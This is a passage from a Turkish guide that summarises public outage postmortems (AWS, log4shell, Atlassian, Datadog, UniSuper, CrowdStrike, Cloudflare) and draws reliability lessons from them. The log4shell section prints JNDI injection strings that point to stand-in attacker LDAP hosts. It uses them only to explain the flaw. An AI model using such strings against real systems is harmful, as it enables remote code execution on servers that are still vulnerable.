3. **Yeni özellik, gerçekçi yük altında test edilmeden kritik altyapıda açıldı.**
4. **Soğuk başlatma:** Tüm sistemi sıfırdan ayağa kaldırmak hiç prova edilmemişti, bu yüzden geri açılış uzun sürdü.

### Genelleştirilebilir dersler

- 🏛️ **Service discovery en yüksek kararlılık sınıfındadır:** Yeni özellikler oraya en son ve en dikkatli gelir.
- 🪞 **Monitoring, izlediği sisteme bağımlı olamaz.** Roblox bu bağımlılığı sonrasında kaldırdı.
- 🧩 **Kritik bağımlılıkları böl:** Tek dev küme yerine birden çok bağımsız küme (cell).
- 🧪 **"Her şey kapalıyken nasıl açarız?"** sorusu prova edilir (black start).

---

## 12. AWS us-east-1 2021 Aralık — Dahili ağ tıkanması

**📅 Tarih:** 7 Aralık 2021 · **🕐 Süre:** ~7 saat · **💥 Etki:** EC2 API, Connect, DynamoDB, Lambda, konsol ve AWS'ye bağlı birçok servis
**📄 Kaynak:** [AWS olay özeti](https://aws.amazon.com/message/12721/)

### Ne oldu?

AWS, servislerini iki ağda çalıştırır: müşteri trafiğinin olduğu **ana ağ** ve izleme, DNS ve iç servislerin olduğu **iç ağ**. Ana ağdaki bir servisin kapasitesini artıran otomatik bir işlem, iç ağdaki çok sayıda client'ta **beklenmedik bir davranış** tetikledi. Bu client'lar aynı anda bağlantı kurmaya çalıştı ve iki ağı bağlayan cihazları tıkadı.

Kritik nokta: Client'ların **retry mantığı, tıkanma anında geri çekilmesi (backoff) gerekirken çekilmedi.** Bu davranış yıllardır fark edilmemiş gizli bir bug'dı. Tıkanma, iç ağdaki **monitoring verisini** de etkiledi. Operatörler sorunu görmekte zorlandı ve teşhis uzadı.

### Genelleştirilebilir dersler

- 🔁 **Backoff + jitter, ağ tıkanmasında tek kurtuluştur.** Retry kodu test edilmeli; "nadiren çalışan kod" bir gün herkeste aynı anda çalışır.
- 🪞 **Monitoring, izlediği ağdan bağımsız bir yoldan akmalı.**
- 🌐 **us-east-1, birçok global kontrol düzlemi bileşenini barındırır.** Kritik iş yükleri için bölge bağımsızlığı tasarımda düşünülür.

---

## 13. log4shell (CVE-2021-44228) — Log satırının kod çalıştırması

**📅 Tarih:** 9 Aralık 2021'de kamuya açıklandı · **💥 Etki:** Java ekosisteminin çok büyük kısmı, CVSS 10.0
**📄 Kaynak:** [NVD kaydı](https://nvd.nist.gov/vuln/detail/CVE-2021-44228)

### Ne oldu?

Java'nın en yaygın log kütüphanesi **Log4j 2**, log mesajındaki `${...}` ifadelerini değerlendiren bir "lookup" özelliğine sahipti. `${jndi:ldap://saldirgan.com/a}` gibi bir ifade loglandığında Log4j, uzak sunucuya bağlanıp oradan **Java sınıfı yükleyebiliyordu**. Saldırganın yapması gereken tek şey, uygulamanın logladığı herhangi bir alana (User-Agent, kullanıcı adı, sohbet mesajı) bu ifadeyi yazmaktı.

```mermaid
sequenceDiagram
  participant S as Saldırgan
  participant App as Java uygulaması
  participant L as Log4j 2
  participant E as Saldırganın LDAP sunucusu
  S->>App: User-Agent: ${jndi:ldap://evil/a}
  App->>L: log.info("UA: " + userAgent)
  L->>E: JNDI lookup
  E-->>L: Uzak Java sınıfı
  Note over L: Sınıf yüklenir ve çalışır<br/>= Remote Code Execution
```

Etkilenen sürümler 2.0-beta9'dan 2.14.1'e kadardı. Düzeltme birkaç turda geldi (2.15.0, 2.16.0, 2.17.x), çünkü ilk yamalar da atlatılabildi.

### Sistemik zayıflıklar

1. **Bir log kütüphanesinde kod yürütme yolu:** Tasarım düzeyinde bir hata, varsayılan olarak açıktı.
2. **Görünmez bağımlılık:** Birçok ekip Log4j'yi doğrudan değil, bir framework'ün dolaylı bağımlılığı olarak kullanıyordu ve var olduğunu bilmiyordu.
3. **Gönüllülerin bakımını yaptığı kritik altyapı.**

### Genelleştirilebilir dersler

- 🔒 **Untrusted input hiçbir katmanda kod yürütmeye dönüşmemeli.** Bu kural log, template ve config için de geçerlidir.
- 📦 **SBOM (Software Bill of Materials):** "Hangi sistemimizde Log4j var?" sorusuna dakikalar içinde cevap verebilmek için.
- 🛡️ **Secure-by-default:** Tehlikeli özellikler varsayılan olarak kapalı gelir.

---

## 14. Atlassian 2022 Nisan — Bakım script'i 883 siteyi sildi

**📅 Tarih:** 5–18 Nisan 2022 · **🕐 Süre:** Bazı müşteriler için 14 güne kadar · **💥 Etki:** 775 müşterinin 883 sitesi silindi
**📄 Kaynak:** [Atlassian post-incident review](https://www.atlassian.com/engineering/post-incident-review-april-2022-outage)

### Ne oldu?

Ekip, eski bir uygulamayı ("Insight – Asset Management") kaldırmak için bir bakım script'i çalıştırdı. İki hata birleşti:

1. Script'e **uygulama ID'leri yerine tüm cloud sitelerinin ID'leri** verildi. Script, silinen şeyin uygulama mı site mi olduğunu ayırt eden bir uyarı içermiyordu.
2. Script hem "silinmek üzere işaretle" hem de "**kalıcı olarak sil**" modunu destekliyordu. Kalıcı silme modunda çalıştırıldı.

Script normal peer review'dan geçmişti, ama review çağrılan endpoint'e ve çağrının nasıl yapıldığına odaklanmıştı; verilen ID listesine değil.

### Restore neden 14 gün sürdü?

- Yedekler vardı. Ancak Atlassian'ın restore süreçleri **tek bir müşteriyi** geri yüklemek için tasarlanmıştı, yüzlerce siteyi aynı anda değil.
- Her site birden çok servisin verisinden oluşuyordu; bunları tutarlı biçimde birleştirmek büyük ölçüde manuel ve yavaştı.

### Genelleştirilebilir dersler

- 🗑️ **Soft delete varsayılan olsun:** Destructive operasyon önce işaretler, kalıcı silme ayrı ve gecikmeli bir adımdır.
- 🏷️ **Tipli ID'ler:** `SiteId` ile `AppId` aynı string tipinde olmamalı. Yanlış ID'yi derleme zamanında veya script girişinde yakalayın.
- 📋 **Destructive script'lerde:** dry-run, silinecek kaynakların insan tarafından okunabilir listesi, iki kişi onayı, önce tek bir test tenant'ı.
- 🪟 **Toplu restore senaryosunu tasarla:** "Tek müşteriyi geri yükleyebiliyoruz" yeterli değil.

```ts
// Tipli ID: yanlış türde ID'yi derleyici yakalar
type SiteId = string & { readonly __brand: 'SiteId' };
type AppId = string & { readonly __brand: 'AppId' };

declare function removeApp(id: AppId): Promise<void>;

const site = 'abc' as SiteId;
// removeApp(site); // ❌ derleme hatası
```

---

## 15. Datadog 2023 Mart — Güvenlik yaması ağı sildi

**📅 Tarih:** 8 Mart 2023 · **🕐 Süre:** 24 saatten fazla · **💥 Etki:** US1, EU1, US3, US4, US5 bölgelerinde tüm servisler
**📄 Kaynak:** [Datadog olay raporu](https://www.datadoghq.com/blog/2023-03-08-multiregion-infrastructure-connectivity-issue/)

### Ne oldu?

Ubuntu 22.04 için bir CVE'yi kapatan **systemd güvenlik yaması** 7 Mart'ta yayınlandı. Datadog'un VM'lerinde unattended upgrades açıktı ve her gün 06:00–07:00 UTC arasında **tüm bölgelerde aynı saatte** güvenlik yamalarını kuruyordu. Yama, `systemd-networkd`'yi yeniden başlattı. systemd v248'den beri `systemd-networkd` başlarken tanımadığı ağ kurallarını siliyordu. Böylece Kubernetes ağını yöneten **Cilium**'un route'ları silindi ve on binlerce node aynı anda ağ bağlantısını kaybetti.

> 💡 Normal bir boot'ta bu sorun görülmez, çünkü `systemd-networkd` Cilium'dan **önce** başlar. Sorun yalnızca çalışan bir sistemde yeniden başlatıldığında ortaya çıkıyordu; bu yüzden testlerde hiç görülmemişti.

```mermaid
flowchart LR
  P["7 Mart: systemd<br/>güvenlik yaması"] --> U["06:00 UTC<br/>TÜM bölgelerde<br/>unattended upgrade"]
  U --> N["systemd-networkd<br/>yeniden başlar"]
  N --> F["Tanımadığı route'ları siler"]
  F --> C["Cilium route'ları gider<br/>container ağı kopar"]
  C --> X["5 bölge, 3 cloud<br/>aynı anda çöker"]
```

### Genelleştirilebilir dersler

- 🌍 **Çoklu bölge ≠ izolasyon.** Aynı değişiklik aynı anda her bölgeye gidiyorsa bölgeler tek bir sistemdir.
- 🔄 **OS güncellemeleri de bir deploy'dur:** bölge bölge, kademeli ve geri alınabilir. Datadog bu eski güncelleme kanalını kapattı.
- 🧪 **"Çalışan sistemde restart" ile "temiz boot" farklı kod yollarıdır.** İkisi de test edilir.
- 📡 Observability platformu, müşterilerinin kör kaldığı an demektir. Bu platformlar ekstra izolasyon ister.

---

## 16. UniSuper / Google Cloud 2024 Mayıs — Boş bir parametre

**📅 Tarih:** Mayıs 2024 · **🕐 Süre:** ~2 hafta · **💥 Etki:** Avustralya'nın büyük emeklilik fonlarından UniSuper'in 600.000'den fazla üyesi hesaplarına erişemedi
**📄 Kaynak:** [Google Cloud açıklaması](https://cloud.google.com/blog/products/infrastructure/details-of-google-cloud-gcve-incident)

### Ne oldu?

Google çalışanları, UniSuper için Google Cloud VMware Engine (GCVE) private cloud'unu kurarken iç bir araç kullandı. Araçta bir parametre **boş bırakıldı**. Boş parametre, sistemin **varsayılan olarak bir yıllık sabit süre** atamasına yol açtı. Bir yıl dolunca sistem, tasarlandığı gibi, private cloud'u **otomatik olarak sildi**. Müşteriye herhangi bir uyarı gitmedi.

UniSuper'in verisi iki farklı Google Cloud bölgesine replike ediliyordu, ama silme işlemi **her iki bölgeyi de** sildi. UniSuper'i kurtaran, verilerinin **başka bir sağlayıcıda** tutulan yedeğiydi. Google olayı "benzeri görülmemiş, tek seferlik" olarak nitelendirdi ve o aracı kaldırdı.

### Genelleştirilebilir dersler

- ❌ **Replikasyon ≠ backup.** Replikasyon silmeyi de kopyalar. Backup, silme işleminden bağımsız bir kopyadır.
- ☁️ **3-2-1 kuralı:** 3 kopya, 2 farklı ortam, 1 tanesi farklı bir yerde (gerekirse farklı bir sağlayıcıda).
- 🕳️ **Tehlikeli varsayılanlar:** Boş bırakılan bir alanın varsayılanı "sil" olmamalı. Boş değer reddedilmeli (fail closed).
- ⏰ **Zamanlı silme işlemleri önceden uyarır** ve sahibinin onayını ister.

---

## 17. CrowdStrike Falcon 2024 Temmuz — Dünyayı durduran içerik güncellemesi

**📅 Tarih:** 19 Temmuz 2024 · **🕐 Süre:** Güncelleme 78 dakikada geri çekildi; makinelerin düzeltilmesi günler sürdü · **💥 Etki:** ~8,5 milyon Windows cihazı
**📄 Kaynak:** [CrowdStrike root cause analizi](https://www.crowdstrike.com/en-us/blog/falcon-content-update-preliminary-post-incident-report/)

### Ne oldu?

CrowdStrike Falcon, Windows çekirdeğinde (kernel) çalışan bir güvenlik sensörü. Sensör, kod güncellemesinin yanında sık sık **içerik** güncellemesi de alır (yeni saldırı kalıpları). 04:09 UTC'de "Channel File 291" adlı içerik güncellemesi gönderildi. Bu dosya için tanımlanan şablon **21 alan** bekliyordu, sensör ise **20 alan** sağlıyordu. 21. alanı okumaya çalışan kod, **sınır dışı bellek okuması** yaptı. Kernel'de bu, mavi ekran (BSOD) demektir. Falcon boot sırasında yüklendiği için makineler **boot döngüsüne** girdi.

```mermaid
flowchart LR
  U["04:09 UTC<br/>Channel File 291<br/>tüm müşterilere"] --> V["Content Validator<br/>bug'lı: dosyayı geçirir"]
  V --> K["Kernel sensörü<br/>21. alanı okur<br/>(sadece 20 var)"]
  K --> B["Out-of-bounds read<br/>→ BSOD"]
  B --> L["Boot → Falcon yüklenir<br/>→ BSOD → boot döngüsü"]
  L --> M["Her makinede manuel<br/>güvenli mod + dosya silme<br/>(BitLocker anahtarı gerekli)"]
```

### Sonuç

- Havayolları, hastaneler, bankalar, yayıncılar durdu.
- Güncelleme 05:27 UTC'de geri çekildi, ama zaten çökmüş makineler kendini düzeltemiyordu. Her birine elle müdahale gerekti.

### Sistemik zayıflıklar

1. **İçerik güncellemesi, kod güncellemesi gibi kademeli dağıtılmadı:** Tüm müşterilere aynı anda gitti.
2. **Doğrulama aracı da bug'lıydı:** Hatalı dosyayı geçerli saydı.
3. **Kernel kodu girdiyi savunmacı biçimde doğrulamıyordu:** Alan sayısı kontrolü yoktu.

### Genelleştirilebilir dersler

- 🐤 **Her güncelleme kanaryalı:** kod, config, içerik. CrowdStrike sonrasında içerik güncellemelerine kademeli dağıtım ve müşteri kontrolü ekledi.
- 🛡️ **Kernel ve düşük seviyeli kodda girdi savunmacı doğrulanır.** "Validator zaten kontrol etti" bir savunma hattı değildir.
- 🔄 **Otomatik kurtarma yolu:** Üst üste çöken bir sürücü bir sonraki boot'ta otomatik devre dışı kalabilmeli.

---

## 18. AWS us-east-1 2025 Ekim — DynamoDB DNS race condition

**📅 Tarih:** 19–20 Ekim 2025 · **🕐 Süre:** ~15 saat (DynamoDB'nin kendisi ~3 saatte düzeldi, zincirleme etkiler sürdü) · **💥 Etki:** DynamoDB, EC2, Lambda, NLB ve bunlara bağlı binlerce uygulama
**📄 Kaynak:** [AWS olay özeti](https://aws.amazon.com/message/101925/)

### Ne oldu?

DynamoDB, bölgesel endpoint'i (`dynamodb.us-east-1.amazonaws.com`) için DNS kayıtlarını otomatik yönetir. Sistemde iki rol vardır: **DNS Planner** yeni planlar üretir, birden fazla **DNS Enactor** bu planları uygular ve eski planları temizler. Gizli bir **race condition** şöyle tetiklendi:

```mermaid
sequenceDiagram
  participant P as DNS Planner
  participant E1 as Enactor 1 (yavaş)
  participant E2 as Enactor 2
  participant D as DNS kaydı
  P->>E1: Plan N
  Note over E1: Olağandışı gecikme
  P->>E2: Plan N+1, N+2, ...
  E2->>D: En yeni planı uygula ✅
  E1->>D: Sonunda ESKİ Plan N'i uygula
  E2->>D: Temizlik: eski planları sil<br/>(Plan N de silinir)
  Note over D: Aktif kayıt silinmiş planı gösteriyor<br/>→ endpoint için BOŞ DNS kaydı
```

Endpoint'in DNS'i boş kalınca DynamoDB'ye yeni bağlantı kurulamadı. DynamoDB'ye bağımlı AWS iç sistemleri (ör. EC2'nin sunucu yönetimi) de bozuldu. DNS düzeltildikten sonra bile birikmiş işler ve zincirleme etkiler yüzünden EC2 ve NLB'nin toparlanması saatler sürdü. AWS, bu DNS otomasyonunu dünya genelinde devre dışı bıraktı ve race condition'a karşı koruma ekledi.

### Genelleştirilebilir dersler

- 🏁 **Dağıtık otomasyonda sıralama garanti değildir.** "Eski plan yeni planın üstüne yazılamaz" gibi değişmezlikler (invariant) kodda zorunlu kılınır: versiyon kontrolü, compare-and-swap.
- 🧹 **Temizlik işleri de veri siler.** "Aktif olanı silmiyorum" kontrolü olmadan çalışan temizlik, tehlikeli bir destructive operasyondur.
- 🔗 **Temel servisin (DynamoDB) arızası, onun üstüne kurulan her şeyin arızasıdır.** Bağımlılık grafiğini bil.
- 🐢 **Kurtarma ≠ düzeltme:** Kök sorun çözüldükten sonra birikmiş iş kuyruğu ve thundering herd ayrıca yönetilir.

---

## 19. Cloudflare 2025 Kasım — Boyutu ikiye katlanan dosya

**📅 Tarih:** 18 Kasım 2025 · **🕐 Süre:** Ana etki ~3 saat (11:20–14:30 UTC), tam düzelme 17:06 UTC · **💥 Etki:** Cloudflare'in 2019'dan beri en kötü kesintisi; çok sayıda site ve uygulama 5xx döndü
**📄 Kaynak:** [Cloudflare postmortem](https://blog.cloudflare.com/18-november-2025-outage/)

### Ne oldu?

Cloudflare'in Bot Management sistemi, makine öğrenmesi modelinin kullandığı **"feature file"** adlı bir dosyayı her birkaç dakikada bir yeniden üretip tüm edge sunucularına dağıtır. Dosya, bir ClickHouse sorgusuyla oluşturuluyordu. Veritabanında yapılan bir **yetki değişikliği**, sorgunun aynı satırları **iki kez** döndürmesine yol açtı. Dosya iki katına çıktı ve proxy yazılımının önceden ayırdığı **sabit feature limitini** aştı. Limit aşımı, edge'lerdeki proxy'nin çökmesine (panic) neden oldu.

```mermaid
flowchart LR
  G["ClickHouse yetki<br/>değişikliği"] --> Q["Sorgu satırları<br/>iki kez döndürür"]
  Q --> F["Feature file<br/>2× büyür"]
  F --> D["Birkaç dakikada bir<br/>tüm edge'lere dağıtılır"]
  D --> L{"Feature sayısı<br/>> sabit limit?"}
  L -- evet --> X["Proxy panic → 5xx"]
  L -- hayır --> OK["Normal"]
```

Teşhisi zorlaştıran bir detay: Dosya her birkaç dakikada bir yeniden üretiliyordu ve yetki değişikliği kümede kademeli yayıldığı için bazen iyi, bazen kötü dosya çıkıyordu. Sistem bir süre çöküp düzelerek dalgalandı. Ekip ilk başta bunun bir DDoS saldırısı olduğundan şüphelendi.

### Genelleştirilebilir dersler

- 📄 **Kendi ürettiğin dosya da "dış girdi"dir.** Boyut, satır sayısı ve şema dağıtımdan önce doğrulanır.
- 🧯 **Limit aşımında çökme yerine güvenli davranış (fail safe):** Eski iyi dosyayı kullanmaya devam et, alarm ver.
- 🐤 **Otomatik üretilen config de kademeli dağıtılır.** "Sadece veri" diye kod disiplininin dışında bırakılmaz.
- 🔍 **Dalgalanan arıza, saldırı gibi görünebilir.** Teşhiste son değişiklikleri (config, yetki, şema) ilk sırada kontrol et.

```ts
// Feature file'ı dağıtmadan önce doğrula; limit aşılırsa
// eski iyi dosyada kal (fail safe), proxy'yi çökertme.
const MAX_FEATURES = 200;

function pickFeatureFile(
  next: readonly string[],
  lastGood: readonly string[],
  log: { warn(msg: string, meta: object): void },
): readonly string[] {
  const hasDuplicates = new Set(next).size !== next.length;
  if (hasDuplicates || next.length > MAX_FEATURES) {
    log.warn('feature file rejected', { size: next.length });
    return lastGood;
  }
  return next;
}
```

---

## ✅ Pozitif Örnek: TigerBeetle ve Deterministic Simulation Testing

**📄 Kaynak:** [TigerBeetle VOPR dokümantasyonu](https://docs.tigerbeetle.com/about/vopr)

Arşivdeki vakaların çoğu "gerçek dünyada hiç denenmemiş bir senaryo"dan doğdu. TigerBeetle (finansal ledger veritabanı) bu senaryoları üretime çıkmadan önce **simülasyonda** yaşatır.

TigerBeetle'ın simülatörü **VOPR**, tüm veritabanı kümesini tek bir süreçte, **deterministik** biçimde çalıştırır. Ağı, diski ve saati simülatör kontrol eder ve kasıtlı olarak bozar:

```mermaid
flowchart TB
  S["🎲 Seed (rastgele sayı)"] --> V["VOPR simülatörü"]
  V --> N["Ağ: partition,<br/>paket kaybı, sıra bozulması"]
  V --> D["Disk: bozuk sektör,<br/>gecikmeli fsync"]
  V --> T["Zaman: hızlandırılmış,<br/>kayan saatler"]
  V --> C["Node'lar rastgele çöker"]
  N & D & T & C --> R{"Değişmezlik<br/>bozuldu mu?"}
  R -- evet --> B["Seed + commit ile<br/>bug birebir tekrar üretilir"]
  R -- hayır --> S
```

- Zaman simülasyonda yaklaşık 700 kat hızlı akar. TigerBeetle simülatörü ~1.000 CPU çekirdeğinde 7/24 çalıştırdığını ve bunun günde yaklaşık iki bin yıllık simüle çalışma süresine denk geldiğini belirtiyor.
- Simülasyon deterministik olduğu için bulunan her bug, **aynı seed ve commit** ile birebir tekrar üretilebilir.

### Dersler

- 🧠 **Determinizm, test edilebilirliğin temelidir.** Zamanı, ağı ve diski soyutlayan kod simüle edilebilir.
- 🎲 **Fuzzing'i sistem seviyesine taşı:** Sadece fonksiyon girdilerini değil, arıza senaryolarını da rastgele üret.
- 🔁 **Bulunan bug'ı tekrar üretebilmek, bulmak kadar değerlidir.**

---

## 🎓 Tüm Vakalardan Sentez

### Tekrar eden temalar

| Tema | Vakalar |
|---|---|
| 🧪 **Backup/restore hiç denenmemiş** | #2 GitLab, #14 Atlassian, #16 UniSuper |
| 💣 **Tek komut / tek değişiklik, sınırsız blast radius** | #1 Knight, #3 S3, #10 Facebook, #14 Atlassian, #16 UniSuper |
| 🐤 **Kanaryasız global dağıtım (kod, config, içerik)** | #6 Cloudflare, #8 Fastly, #9 Akamai, #15 Datadog, #17 CrowdStrike, #19 Cloudflare |
| 🪞 **Monitoring/araçlar izlediği sisteme bağımlı** | #3 S3, #10 Facebook, #11 Roblox, #12 AWS |
| 🔁 **Retry storm, autoscaling ve thundering herd ile büyüme** | #7 Slack, #12 AWS, #18 AWS |
| 😴 **Gizli koşul: dead code, uyuyan bug, race condition** | #1 Knight, #8 Fastly, #12 AWS, #15 Datadog, #18 AWS |

```mermaid
mindmap
  root((Kesintileri<br/>önlemek))
    Dağıtım
      Kod, config, içerik: hepsi kanaryalı
      Atomik deploy
      Hızlı ve prova edilmiş rollback
    Veri
      Restore drill, ölçülmüş RTO
      Replikasyon ≠ backup
      Soft delete
    Blast radius
      Tool içinde limit
      Cell mimarisi
      Bölgeler arası kademeli değişiklik
    Bağımlılık
      Out-of-band monitoring
      Out-of-band erişim
      Bağımlılık grafiği
    Dayanıklılık
      Backoff + jitter
      Doğru autoscaling sinyali
      Fail safe limitler
```

### Staff+ kontrol listesi (her sistem için)

- [ ] Restore drill takvimde mi? RTO **ölçülmüş** mü?
- [ ] En tehlikeli komutun **blast radius limiti** tool'un içinde var mı?
- [ ] Status sayfası ve monitoring **out-of-band** mi?
- [ ] Kurtarma araçları, kurtarmaya çalıştıkları sisteme bağımlı değil, değil mi?
- [ ] Kod, config **ve içerik** güncellemeleri kanaryalı mı?
- [ ] Değişiklikler bölgelere **aynı anda değil, sırayla** mı gidiyor?
- [ ] Client retry'da **exponential backoff + jitter + circuit breaker** var mı ve test ediliyor mu?
- [ ] Autoscaling sinyali, ağ sorunu altında yanlış karar verir mi?
- [ ] Destructive operasyonlar **soft delete** ile mi başlıyor? Tenant düzeyinde restore var mı?
- [ ] Backup'lar silme işleminden bağımsız mı (farklı hesap, bölge veya sağlayıcı)?
- [ ] Üretilen config dosyaları dağıtımdan önce **doğrulanıyor** mu? Limit aşımında sistem çöker mi?
- [ ] Simulation veya chaos testleri gerçekçi arıza senaryolarını kapsıyor mu?

---

## ⚠️ Postmortem Anti-Pattern'leri

| Anti-Pattern | Neden Tehlikeli | Doğru Yaklaşım |
|---|---|---|
| **Blame culture** | İnsanlar hata gizler, olaylar raporlanmaz, öğrenme durur | Blameless postmortem: "Sistem insanın hata yapmasına nasıl izin verdi?" |
| **Action item takipsizliği** | 15 action item çıkar, hiçbiri yapılmaz | Her item'a sahip + tarih + ticket; haftalık takip |
| **Sadece tetikleyiciye odaklanma** | "Deploy geri alındı, sorun çözüldü" | Gizli koşulları ve büyütücüleri çıkar (5 Whys yerine katkıda bulunan faktörler zinciri) |
| **Kahraman kültürü** | "Ali 3 saatte düzeltti" → Ali tatildeyken aynı sorun | Runbook + otomasyon; tek kişiye bağımlılık bir SPOF'tur |
| **Küçük olayları yazmamak** | Desenler görünmez kalır | Her olaya en az mini postmortem: timeline + 3 action item |
| **Şablon doldurmak** | Her seferinde "monitoring iyileştirilecek" | Ölçülebilir aksiyon: "X metriğine Y eşiğiyle alarm" |

---

## 📚 İleri Okuma

- [danluu/post-mortems](https://github.com/danluu/post-mortems) — kamuya açık postmortem'lerin derlendiği liste
- John Allspaw — *Blameless PostMortems and a Just Culture* (Etsy, 2012)
- Richard Cook — *How Complex Systems Fail* (1998): 18 maddelik, birkaç sayfalık kısa bir metin; mutlaka okunmalı
- Google — *Site Reliability Engineering*, Bölüm 15: *Postmortem Culture: Learning from Failure* ([sre.google](https://sre.google/sre-book/postmortem-culture/))
- Hollnagel, Woods, Leveson — *Resilience Engineering: Concepts and Precepts*
- TigerBeetle — [Simulation Testing For Liveness](https://tigerbeetle.com/blog/2023-07-06-simulation-testing-for-liveness/)

> [⬅️ Pratik klasörü](README.md) · [📚 Sözlük](../glossary/terim-sozlugu.md) · [🔬 Kaynakça](../kaynakca.md) · [📋 Postmortem şablonu](../templates/postmortem-sablon.md)
